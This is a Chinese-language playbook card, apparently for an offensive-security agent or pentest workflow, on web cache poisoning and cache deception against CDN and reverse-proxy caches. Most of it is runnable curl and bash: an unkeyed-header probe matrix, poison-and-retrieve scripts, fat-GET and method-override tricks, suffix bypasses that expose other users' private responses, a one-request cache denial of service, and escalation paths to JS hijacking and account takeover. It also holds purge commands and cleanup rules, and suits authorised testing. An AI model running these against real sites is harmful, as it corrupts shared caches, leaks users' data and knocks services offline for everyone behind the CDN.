---
name: cache-poisoning
aliases: ["缓存键到底怎么测", "响应带Age头是有缓存吗", "html被缓存了怎么投毒", "换个头内容变但还HIT"]
description: >-
  CDN/反代缓存层工序卡。触发：响应带 `X-Cache`/`CF-Cache-Status`/`Age`/`X-Served-By`/`X-Varnish`，
  而 HTML（不是静态资源）也带 `Cache-Control: public` / `max-age`；某些请求头一改响应内容就变，
  但 `X-Cache` 照样 HIT；发现 `/account/profile/x.css` 这类路径直接吐用户数据；
  缓存键看起来不含 Host / X-Forwarded-*。
  产出：缓存键与未键控输入的分界证据、一次可复现的投毒（含**独立第二客户端**取回）、
  以及清理/止损动作记录。
group: http
chain_stage: ② 互联网资产权限·缓存层
absorbed:
  - web-cache-poisoning
  - web-cache-deception
  - web-cache-attacks
  - hunt-cache-poison
version: 1.0.0
---

# 缓存投毒与缓存欺骗

## 一、触发信号

- 缓存层指纹：`X-Cache: HIT|MISS`、`CF-Cache-Status`、`Age:`、`X-Served-By`、`X-Proxy-Cache`、`X-Varnish`、`Akamai-Cache-Status`、`X-Cache-Key`。
- HTML 响应带 `Cache-Control: public, max-age=N` 或 `Surrogate-Control: max-age=N`（静态资源之外的可缓存 HTML 才是面）。
- `Vary` 缺失，或只有 `Vary: Accept-Encoding`（说明 Cookie / Origin / UA 都可能未键控）。
- 响应体里出现由请求头拼出来的绝对 URL：`<base href>`、`<script src="//...">`、`og:url`、`<link rel=canonical>`。
- 静态后缀能打到动态路径：`/account/profile/hack.css`、`/api/user/info/hack.js` 返回 200 且内容是用户私有数据。
- `Age` 随请求递增、但内容随我的某个头变化 → 该头没进键。

## 二、判据（四档）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `cache-poisoning-confirmed` | 三条同时成立：① 带未键控头投毒后，**去掉该头**再取回，响应里仍含我注入的唯一标记 `CPX<8位>`；② **独立第二客户端**（不同 UA、无 Cookie 全新 curl 或无痕浏览器）取到同一份含标记响应，且 `Age > 0` 或 `X-Cache: HIT`；③ 缓存 TTL 内可重复 | 缓存键构成、未键控头名、TTL、两次客户端原始响应头、影响窗口起止时间 |
| `cache-poisoning-unverified` | 反射存在（响应含标记）但 `X-Cache` 一直 MISS；或 HIT 只在我重复带同一个头时出现（说明该头**进了**缓存键，不是未键控） | 两个方向的 `X-Cache` 序列 |
| `cache-poisoning-hint` | 有缓存层 + 有未键控反射，但 `Cache-Control: no-store`/`max-age=0`/`private`，或响应 Vary 覆盖了该头 | 命中的头名 + 为什么持久化不了 |
| `false-positive` | 标记只是我这个响应的 echo（`X-Cache: MISS`、`Age: 0`）；HIT 的是本来就静态相同的资源；浏览器本地缓存假象；`Vary: Cookie` 使每会话独立；`Vary: Origin` 存在（CORS 头不会跨源污染） | 排除原因（写明是哪一条） |

**硬门槛**：投毒必须被**第二个独立客户端**读到。自己投自己读只算反射，一律 `unverified`。
缓存欺骗（CPD）另有一条硬门槛：必须证明「受害者私有响应落进了公共缓存」——用一个账号的数据在另一个无凭证客户端能读到。

## 三、命令

### 3.0 安全窗（投毒会影响所有后续用户）

投毒窗口内按这个做，别把整站打花：只投**自己独占的路径**（`?cp=CPXxxxx` 或 `/cp-CPXxxxx/`）优先；必须在生产路径投毒时，先记起止时间、投完立刻 purge（§3.7）、报告里写清窗口。
单路径投毒深度 ≤1 个标记，不做「把首页 JS 全换成我的」这种全站污染。

### 3.1 缓存层与键的基线

```bash
export T=<TARGET>; export R=$(openssl rand -hex 4)
curl -sS -D- -o /dev/null "https://$T/?cp=$R" | grep -iE 'x-cache|cf-cache-status|age:|cache-control|surrogate-control|vary:|x-served-by|x-cache-key'
```

### 3.2 未键控头探测矩阵（一击一测，看谁改响应又不变键）

```bash
export T=<TARGET>; export R=$(openssl rand -hex 3); export M="CPX$R"
HDRS=("X-Forwarded-Host" "X-Forwarded-Scheme" "X-Forwarded-Proto" "X-Forwarded-Port" "X-Forwarded-Prefix" \
      "X-Original-URL" "X-Rewrite-URL" "X-Original-Host" "X-Host" "X-Forwarded-Server" "Forwarded" "X-HTTP-Method-Override" "Base-Url" "X-Wap-Profile")
for h in "${HDRS[@]}"; do
  v="$M.example.net"
  case "$h" in X-Forwarded-Scheme|X-Forwarded-Proto) v=nothttps;; X-HTTP-Method-Override) v=GET;; esac
  a=$(curl -sS -D /tmp/a.h "https://$T/?cp=$R" -H "$h: $v" | grep -c "$M")
  b=$(curl -sS -D /tmp/b.h "https://$T/?cp=$R" -H "$h: $v" | grep -c "$M")
  printf '%-24s echo=%s/%s  %s\n' "$h" "$a" "$b" "$(grep -ioE 'x-cache: *[a-z]+' /tmp/b.h | head -1)"; sleep 1
done
```

读法：`echo=1/1` 且第二发仍是 `MISS` → 该头未键控但没缓存；`echo=1/1` 且第二发 `HIT` → **这就是投毒面**。

### 3.3 投毒 → 干净取回（判据核心，一次跑完）

```bash
export T=<TARGET>; export R=$(openssl rand -hex 4); export M="CPX$R"; P="/?cp=$R"
# ① 投毒（带未键控头；URL 里的 cp 只给人看，若它进了缓存键就把 cp 去掉）
curl -sS -o /dev/null -w 'poison:%{http_code}\n' -H "X-Forwarded-Host: $M.example.net" "https://$T$P"; sleep 1
# ② 干净取回（不带任何投毒头，全新 UA，无 Cookie）+ ③ 第二独立客户端
curl -sS -D /tmp/clean.h -A "Mozilla/5.0 cpcheck" "https://$T$P" -o /tmp/clean.b
grep -c "$M" /tmp/clean.b && grep -iE 'x-cache|age:' /tmp/clean.h
curl -sS -A "curl/8 independent" "https://$T$P" | grep -c "$M"
```

`grep -c` 两处都 ≥1 且 ② 的 `X-Cache: HIT`（或 `Age` > 0）→ `confirmed`。

### 3.4 反射点定位（投毒成功后再做，决定能升到哪一级）

```bash
# 绝对 URL 反射：看投毒后 mydomain 落在什么上下文
curl -sS -H "X-Forwarded-Host: $M.example.net" "https://$T/?cp=$R" | grep -oE '.{60}CPX[0-9a-f]+.{60}'
# <script src="//CPX.../a.js"> 全站 JS 劫持（最高）｜<base href="//CPX.../"> 相对链接劫持
# <a href="//CPX.../reset?..."> 重置链接投毒｜仅 <meta property=og:url> 低危害，只算 hint
```

### 3.5 Fat GET / 方法覆盖（键按方法算时的缺口）

```bash
curl -sS -X GET "https://$T/api/search?cp=$R" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-binary "callback=CPX$R" | grep -c "CPX$R"
curl -sS -X POST "https://$T/api/data?cp=$R" -H "X-HTTP-Method-Override: GET" \
  --data-binary "inject=CPX$R" | grep -c "CPX$R"
```

### 3.6 缓存欺骗（CPD，私有响应被公共缓存）

```bash
# 步骤 1：验证后缀不改变路由（后端仍走动态）
for s in ".css" ".js" ".png" ".ico" ".woff2" "%00.css" "%3f.css" ";.css"; do printf '%-10s ' "$s"
  curl -sS -o /dev/null -w '%{http_code} %{size_download}B ' -b "<COOKIE>" "https://$T/api/user/info$s"
  curl -sS -D- -o /dev/null -b "<COOKIE>" "https://$T/api/user/info$s" | grep -ioE 'x-cache: *[a-z]+|content-type: [^;]+' | tr '\n' ' '; echo
done
# 步骤 2：无 Cookie 客户端取同一 URL —— 若拿到用户数据即 CPD 成立
curl -sS "https://$T/api/user/info.css" | head -c 400
```

判据：步骤 2 无凭证仍返回**该用户**数据（含手机号/订单/余额）→ `confirmed`（数据面），并把「触发 URL + 缓存时效」写进证据。

### 3.7 清理与止损（投毒后必须做，按缓存层选一条）

```bash
# Cloudflare
curl -sS -X POST "https://api.cloudflare.com/client/v4/zones/<CF_ZONE>/purge_cache" \
  -H "Authorization: Bearer <CF_TOKEN>" -H "Content-Type: application/json" \
  --data "{\"files\":[\"https://<TARGET>/<PATH>\"]}"
# Fastly
curl -sS -X PURGE "https://<TARGET>/<PATH>" -H "Fastly-Key: <FASTLY_KEY>"
# Akamai
curl -sS -X POST "https://<AKAMAI_HOST>/ccu/v3/invalidate/url/production" \
  -H "Content-Type: application/json" --data '{"objects":["https://<TARGET>/<PATH>"]}'
# Varnish
varnishadm -S /etc/varnish/secret "ban req.url ~ ^/<PATH>$"
# nginx proxy_cache
grep -rl "<PATH>" /var/cache/nginx | xargs -r rm -f
# 兜底（无法 purge 时）：让该键失效 + 立刻通报
curl -sS -o /dev/null "https://$T/<PATH>?cb=$(date +%s)"
```

### 补充：hunt-cache-poison 的可执行细节

**错误响应也会被缓存 → 一条请求打瘫全站（DoS 面，本卡 §3.4 的反射分类里没有这一档）**

```bash
# 用非法主机名让源站回 4xx，CDN 会把这份错误响应缓存到公共键上
curl -s -I -H "X-Forwarded-Host: aaaaaaaaaaa.invalid" "https://<TARGET>/js/app.js"
curl -s -I "https://<TARGET>/js/app.js" | grep 'HTTP/'      # 干净客户端也拿到错误页 = 所有该资产的页面全部坏
```

判据：干净客户端取到的是 4xx/错误页而非原 JS；影响 = 共享该 CDN 路径的所有站点/门店，单次请求、TTL 内持续。

**`Origin` 头 → ACAO 缓存投毒**：`Access-Control-Allow-Origin` 由 `Origin` 反射且响应可缓存 ⇒ 把 `Origin: https://evil.example` 投进公共键，之后所有受害者页面都允许 evil 跨域读取。

**WCD 的冷门后缀（绕 Cloudflare Cache Deception Armor 这类允许表）**：`.css`/`.js`/`.jpg`/`.ico` 被规则覆盖时，换 `.avif`、`.woff2`、`.wasm`、`;.css`、`%2e%2ecss`——同一份认证 HTML 只要后缀能命中「静态资源」规则就会进公共缓存。

**HPP 让缓存键与实际渲染参数错位**：

```bash
curl -s "https://<TARGET>/page?legit=1&param=CANARY" | grep CANARY        # 缓存键 = 完整串（含 param）
curl -s "https://<TARGET>/page?legit=1" | grep CANARY                      # 受害者访问短串，是否命中同一份
```

**未键控头补充清单**（本卡 §3.2 矩阵之外还该打的）：`X-HTTP-Host-Override`、`X-Forwarded-Server`、`X-Forwarded-Port`、`Forwarded: host=evil.com`、`True-Client-IP`；值侧再试编码与大小写变体：`X-Forwarded-Host: evil%2ecom`、`x-forwarded-host`、`X-FORWARDED-HOST`（部分 WAF 正则不忽略大小写）。

**两条判据细节（决定报告能不能过 triage）**

- `Cache-Control: no-cache` 在客户端发**不等于**阻止存储：RFC 7234 只要求重新验证，Cloudflare/Fastly/Akamai 对可缓存资产基本忽略。要落新键就用唯一 `?cb=`；要判「是否真进了缓存」只看 `X-Cache`/`Age`。
- 影响必须落进四档之一：① 会话/账户接管（响应里带凭据或 token）② 执行攻击者 JS（`<script src>` 被换）③ **服务不可用**（上面那条 4xx 缓存）④ 敏感数据泄露（认证响应被公共缓存）。只有「响应头怪怪的」= 不成案。

**持续性与 POP**：TTL 短的（`max-age=5`）要么把投毒+取回压进同一脚本，要么在 TTL 到期前循环补投；验证命中位置要写具体 POP/城市（`Akamai-Cache-Status`、`X-Served-By`、`CF-Ray` 尾缀），本地 HIT 不代表用户所在 POP 有；追长 TTL 时优先走特定 POP 的出口。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 投毒含他人数据且可复现 | 数据面定级 + 脱敏样本 | `api-data-exfil` |
| 投毒点是 `<script src>` | 全站 JS 劫持 → 打后台会话 | `xss-to-admin` |
| `<a href>` 重置链接被投毒 | 拿 token 消费 | `host-header-attacks`、`password-reset-ato` |
| CPD 读到他人私有响应 | 会话面与触发路径 | `session-token-lifecycle` |
| 缓存键只对某头不敏感但对协议敏感 | 走私 + 缓存 | `http-smuggling` |
| 只到 hint（无 TTL） | 不升级，记一条 hint | `cdn-origin-trace`（换源站再看） |

## 五、常见假阴性（这几条最容易判成"缓存不可投毒"）

1. **每次都带 `?cb=`**：缓存键永远不同，永远 MISS，于是判「不可缓存」。先去掉 cb 跑一次。
2. **用浏览器自带缓存判 HIT**：浏览器 304 与 CDN HIT 是两回事，看 `X-Cache`/`Age`，不看 304。
3. **请求带 `Cache-Control: no-cache`/`Pragma`**：部分 CDN 会绕过缓存，整轮探测全 MISS。
4. **`Vary: Cookie` 或 `Vary: User-Agent`**：每会话/每 UA 独立缓存，看起来投毒不生效；若 `Vary: User-Agent`，把同一个 UA 固定住再投。
5. **多 POP 分发**：本地 HIT 不代表用户所在 POP 有；Akamai/Cloudflare 尤甚，报告里写「在 <POP/城市> 命中」。
6. **TTL 极短（`max-age=5`）**：手速不够就抓空。投毒与取回之间不要人工停顿，压进一个脚本。
7. **标记来自 CDN 自己的回显头 / HTTP 上测但应用跳 HTTPS**：`X-Cache-Key: ...CPX...` 是头不是 body，换标记位置；跳转场景被缓存的是 302，判据要看 `Location`。

## 六、清理与留痕

- 投毒窗口起止时间、命中路径、TTL 必记；报告里写「影响窗口 = T1–T2，已 purge / 无法 purge」，purge 结果贴回显（Cloudflare 返回 `{"success":true,...}`），别只写「已清理」。
- 若抓到他人数据：只留脱敏样本（前 4 位 + 长度 + sha256），原文当场删。
- 自己的 collector / 投毒页面下线，`/var/www` 里不留测试文件。
- 缓存键矩阵表（头名 → 是否进键 → 是否改变响应）作为附件入卷，这是后续任何人复现的唯一依据。
- 报告字段：缓存层组件 / 缓存键构成 / 未键控头 / TTL / 独立客户端取回证据 / 清理动作。

## 七、与相邻卡的分工

- `host-header-attacks`：Host 语义（重置链接、vhost 路由）归那张；本卡只关心「这个头有没有进缓存键」。
- `http-smuggling`：走私制造协议错位，本卡消费错位后的缓存效果。
- `session-token-lifecycle`：CPD 拿到的是会话相关数据时，会话可否复用由那张判。
- `xss-to-admin`：投毒落到 XSS 之后，怎么打后台是那张的事。
- `cdn-origin-trace`：换源站直连常能把「看起来不可缓存」变成可缓存，先找源站再回来。
